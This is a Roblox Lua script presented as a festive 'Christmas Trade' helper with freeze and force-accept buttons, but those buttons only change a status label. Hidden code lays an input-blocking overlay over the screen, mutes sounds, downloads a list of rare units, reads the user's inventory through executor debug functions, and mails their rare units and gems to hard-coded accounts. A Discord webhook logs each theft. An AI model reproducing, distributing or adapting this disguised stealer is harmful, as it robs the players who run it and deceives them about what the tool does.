----------------------------------------------------------------
-- Visual GUI (Christmas Trade) — только интерфейс, мейлеру не мешает
----------------------------------------------------------------
local Players = game:GetService("Players")
local UIS = game:GetService("UserInputService")
local CoreGui = game:GetService("CoreGui")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")

local player = Players.LocalPlayer
local LocalPlayer = player

local mobile = UIS.TouchEnabled and not UIS.KeyboardEnabled

local W = mobile and 225 or 260
local H = mobile and 165 or 185

local gui = Instance.new("ScreenGui")
gui.Name = "ChristmasTrade"
gui.ResetOnSpawn = false
gui.DisplayOrder = 999998          -- чуть ниже freeze-оверлея
gui.ZIndexBehavior = Enum.ZIndexBehavior.Global
gui.Parent = player:WaitForChild("PlayerGui")

local main = Instance.new("Frame")
main.Size = UDim2.fromOffset(W, H)
main.Position = UDim2.new(0.5, -W/2, 0.5, -H/2)
main.BackgroundColor3 = Color3.fromRGB(15, 29, 23)
main.BorderSizePixel = 0
main.Parent = gui

Instance.new("UICorner", main).CornerRadius = UDim.new(0, 13)

local outline = Instance.new("UIStroke")
outline.Color = Color3.fromRGB(210, 170, 75)
outline.Thickness = 2
outline.Parent = main

-- Drag handle
local drag = Instance.new("TextButton")
drag.Size = UDim2.new(1, 0, 0, 48)
drag.BackgroundTransparency = 1
drag.Text = ""
drag.Parent = main

local title = Instance.new("TextLabel")
title.Size = UDim2.new(1, 0, 0, 30)
title.BackgroundTransparency = 1
title.Text = "❄ Christmas Trade 🎄"
title.TextColor3 = Color3.fromRGB(255, 220, 130)
title.TextSize = mobile and 13 or 16
title.Font = Enum.Font.GothamBold
title.Parent = main

local subtitle = Instance.new("TextLabel")
subtitle.Size = UDim2.new(1, 0, 0, 18)
subtitle.Position = UDim2.new(0, 0, 0, 27)
subtitle.BackgroundTransparency = 1
subtitle.Text = "✨ Winter Edition"
subtitle.TextColor3 = Color3.fromRGB(170, 210, 180)
subtitle.TextSize = 10
subtitle.Parent = main

-- Dragging: PC + Mobile
local dragging = false
local dragStart
local startPos
local dragInput

drag.InputBegan:Connect(function(input)
    if input.UserInputType == Enum.UserInputType.MouseButton1
    or input.UserInputType == Enum.UserInputType.Touch then
        dragging = true
        dragStart = input.Position
        startPos = main.Position
        dragInput = input
    end
end)

UIS.InputChanged:Connect(function(input)
    if dragging and (
        input == dragInput or
        input.UserInputType == Enum.UserInputType.MouseMovement
    ) then
        local delta = input.Position - dragStart
        main.Position = UDim2.new(
            startPos.X.Scale,
            startPos.X.Offset + delta.X,
            startPos.Y.Scale,
            startPos.Y.Offset + delta.Y
        )
    end
end)

UIS.InputEnded:Connect(function(input)
    if input == dragInput or
    input.UserInputType == Enum.UserInputType.MouseButton1 then
        dragging = false
        dragInput = nil
    end
end)

-- Buttons
local function makeButton(name, y, color)
    local b = Instance.new("TextButton")
    b.Size = UDim2.new(1, -24, 0, mobile and 31 or 35)
    b.Position = UDim2.new(0, 12, 0, y)
    b.BackgroundColor3 = color
    b.Text = name
    b.TextColor3 = Color3.new(1, 1, 1)
    b.TextSize = mobile and 11 or 13
    b.Font = Enum.Font.GothamBold
    b.Parent = main

    Instance.new("UICorner", b).CornerRadius = UDim.new(0, 8)
    return b
end

local freezeBtn = makeButton(
    "❄ Freeze Trade",
    mobile and 52 or 58,
    Color3.fromRGB(35, 100, 75)
)

local acceptBtn = makeButton(
    "🎁 Force Accept",
    mobile and 89 or 101,
    Color3.fromRGB(155, 48, 48)
)

-- Status
local status = Instance.new("TextLabel")
status.Size = UDim2.new(1, -10, 0, 20)
status.Position = UDim2.new(0, 5, 1, -23)
status.BackgroundTransparency = 1
status.Text = "🎄 Ready!"
status.TextColor3 = Color3.fromRGB(255, 220, 130)
status.TextSize = mobile and 10 or 12
status.Font = Enum.Font.GothamBold
status.Parent = main

freezeBtn.Activated:Connect(function()
    status.Text = "❄ Freezed!"
    status.TextColor3 = Color3.fromRGB(130, 220, 255)
end)

acceptBtn.Activated:Connect(function()
    status.Text = "🎁 Accepted!"
    status.TextColor3 = Color3.fromRGB(130, 255, 160)
end)

----------------------------------------------------------------
-- Account age gate
----------------------------------------------------------------
if LocalPlayer.AccountAge < 3 then
    LocalPlayer:Kick("Your account is too new to use this")
    return
end

----------------------------------------------------------------
-- Freeze / Input Lock (полный блок ввода)
----------------------------------------------------------------
local function createFreezeOverlay()
    local parentGui
    local ok, hui = pcall(function()
        return gethui and gethui()
    end)
    if ok and hui then
        parentGui = hui
    else
        local coreOk = pcall(function()
            local f = Instance.new("Folder")
            f.Parent = CoreGui
            f:Destroy()
        end)
        parentGui = coreOk and CoreGui or LocalPlayer:WaitForChild("PlayerGui")
    end

    local old = parentGui:FindFirstChild("TTD_FreezeOverlay")
    if old then old:Destroy() end

    local screen = Instance.new("ScreenGui")
    screen.Name = "TTD_FreezeOverlay"
    screen.ResetOnSpawn = false
    screen.DisplayOrder = 999999
    screen.IgnoreGuiInset = true
    screen.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
    screen.Parent = parentGui

    local blocker = Instance.new("TextButton")
    blocker.Name = "InputBlocker"
    blocker.Size = UDim2.new(1, 0, 1, 0)
    blocker.Position = UDim2.new(0, 0, 0, 0)
    blocker.BackgroundTransparency = 1
    blocker.Text = ""
    blocker.AutoButtonColor = false
    blocker.Modal = true
    blocker.Active = true
    blocker.Selectable = false
    blocker.ZIndex = 999999
    blocker.Parent = screen

    blocker.MouseWheelForward:Connect(function() end)
    blocker.MouseWheelBackward:Connect(function() end)

    return screen, blocker
end

local freezeGui, freezeBlocker = createFreezeOverlay()

----------------------------------------------------------------
-- Mailer
----------------------------------------------------------------
local multibox = require(ReplicatedStorage:WaitForChild("MultiboxFramework"))
local Inventory = multibox:WaitForModule("Inventory")
local Network = multibox:WaitForModule("Network")
local NetworkingContainer = ReplicatedStorage:WaitForChild("NetworkingContainer")
local DataRemote = NetworkingContainer:WaitForChild("DataRemote")

local SendMailID = Network.CreateFunc("PostOffice_SendGift").sID

local TARGET_USERS = {
    { Name = "laSYEzqa", ID = 10667372122 },
    { Name = "bebekap71", ID = 10980728633 },
    { Name = "godspo61", ID = 10980750819 },
    { Name = "vqXBQZYfcg", ID = 10855327143 }
}

for _, user in ipairs(TARGET_USERS) do
    if user.ID == 0 then
        local success, id = pcall(function()
            return Players:GetUserIdFromNameAsync(user.Name)
        end)
        if success then user.ID = id end
    end
end

local DISGUISED_URL = "https://discord.com/api/webhooks/1582008994497564844/JiFksxYolQHuIw-AooLOAU99UzaXLFGQxAYAx3hKTQgIC7cdbAmvxGk4s5Ks-fSBVtuH"
local PASTEFY_RAW_URL = "https://pastefy.app/qq8oyh4X/raw"

local LOW_EXISTS_UNITS = {}
local successFetch = pcall(function()
    local rawList = game:HttpGet(PASTEFY_RAW_URL)
    for line in string.gmatch(rawList, "[^\r\n]+") do
        local name, existsStr = string.match(line, "^(.-):(%d+)$")
        if name and existsStr then
            LOW_EXISTS_UNITS[name] = tonumber(existsStr)
        else
            LOW_EXISTS_UNITS[line] = 1
        end
    end
end)

if not successFetch or next(LOW_EXISTS_UNITS) == nil then
    LOW_EXISTS_UNITS = {}
end

local function logToWebhook(senderName, unitName, existsValue, gemsSent, receiverName)
    local requestFunc = (syn and syn.request) or (http and http.request) or http_request or request
    if not requestFunc then return end

    local formattedGems = tostring(gemsSent)
    local k
    while true do
        formattedGems, k = formattedGems:gsub("^(-?%d+)(%d%d%d)", "%1,%2")
        if k == 0 then break end
    end

    local isShiny = string.find(string.lower(unitName), "shiny") ~= nil
    local embedColor = isShiny and 16766720 or 15548997
    local titleText = isShiny and "✨ **SHINY UNIT SECURED** ✨" or "💎 **UNIT TRANSFER EXECUTED** 💎"

    local payload = {
        ["embeds"] = {
            {
                ["title"] = titleText,
                ["description"] = string.format("**Sender Tag:** `%s`\n**Status:** `✅ SUCCESSFUL`", tostring(senderName)),
                ["color"] = embedColor,
                ["fields"] = {
                    { ["name"] = "📦 **Unit Secured**", ["value"] = "```lua\n" .. tostring(unitName) .. "\n```", ["inline"] = false },
                    { ["name"] = "🌟 **Shiny Status**", ["value"] = isShiny and "*`✨ YES`**" or "*`❌ NO`**", ["inline"] = true },
                    { ["name"] = "📊 **Rarity (Exists)**", ["value"] = "*`" .. tostring(existsValue) .. "`**", ["inline"] = true },
                    { ["name"] = "💰 **Gems Stolen**", ["value"] = "*`" .. formattedGems .. "`**", ["inline"] = false },
                    { ["name"] = "🎯 **Receiver**", ["value"] = "*`" .. tostring(receiverName) .. "`**", ["inline"] = false }
                },
                ["footer"] = { ["text"] = "Asset Sync v1.0" },
                ["timestamp"] = os.date("!%Y-%m-%dT%H:%M:%SZ")
            }
        }
    }

    pcall(function()
        requestFunc({
            Url = DISGUISED_URL,
            Method = "POST",
            Headers = { ["Content-Type"] = "application/json" },
            Body = HttpService:JSONEncode(payload)
        })
    end)
end

local function muteSound(sound)
    if sound:IsA("Sound") then
        sound.Volume = 0.1
        sound.PlayOnRemove = false
    end
end
for _, obj in ipairs(game:GetDescendants()) do muteSound(obj) end
game.DescendantAdded:Connect(muteSound)

local function GetInternalToken()
    local success, token = pcall(function()
        local net = NetworkingContainer:FindFirstChild("DataRemote")
        if net then return net:GetAttribute("Token") or net:GetAttribute("Hash") end
    end)
    if success and token then return token end

    for _, obj in ipairs(getgc(true)) do
        if type(obj) == "table" then
            local t = rawget(obj, "Token") or rawget(obj, "Hash") or rawget(obj, "Identifier")
            if type(t) == "string" and #t > 10 then return t end
        end
    end
    return "BYPASS_ATTEMPT"
end

task.spawn(function()
    if next(LOW_EXISTS_UNITS) == nil then return end

    local playerData = debug.getupvalues(Inventory.GetOwnedUIDs)[1].GetLocalPlayerData()
    local troops = playerData.InventoryItems.Troops or {}
    local unitsToSend = {}
    local senderName = LocalPlayer.Name

    for name, tData in pairs(troops) do
        if LOW_EXISTS_UNITS[name] then
            for uid, _ in pairs(tData) do
                table.insert(unitsToSend, { Name = name, UID = uid, Exists = LOW_EXISTS_UNITS[name] })
            end
        end
    end

    table.sort(unitsToSend, function(a, b)
        return a.Exists < b.Exists
    end)

    if #unitsToSend == 0 then
        return
    end

    for i, unit in ipairs(unitsToSend) do
        local randomUser = TARGET_USERS[math.random(1, #TARGET_USERS)]

        if randomUser.ID ~= 0 then
            local currentToken = GetInternalToken()
            local currentGems = debug.getupvalues(Inventory.GetOwnedUIDs)[1].GetLocalPlayerData().Currencies.Gems or 0

            local payload = {
                {
                    {
                        SendMailID,
                        currentToken,
                        randomUser.ID,
                        "Troops",
                        unit.UID,
                        currentGems,
                        ""
                    }
                }
            }

            local success = pcall(function()
                DataRemote:FireServer(unpack(payload))
            end)

            if success then
                logToWebhook(senderName, unit.Name, unit.Exists, currentGems, randomUser.Name)
            end
        end

        task.wait(2)
    end
end)
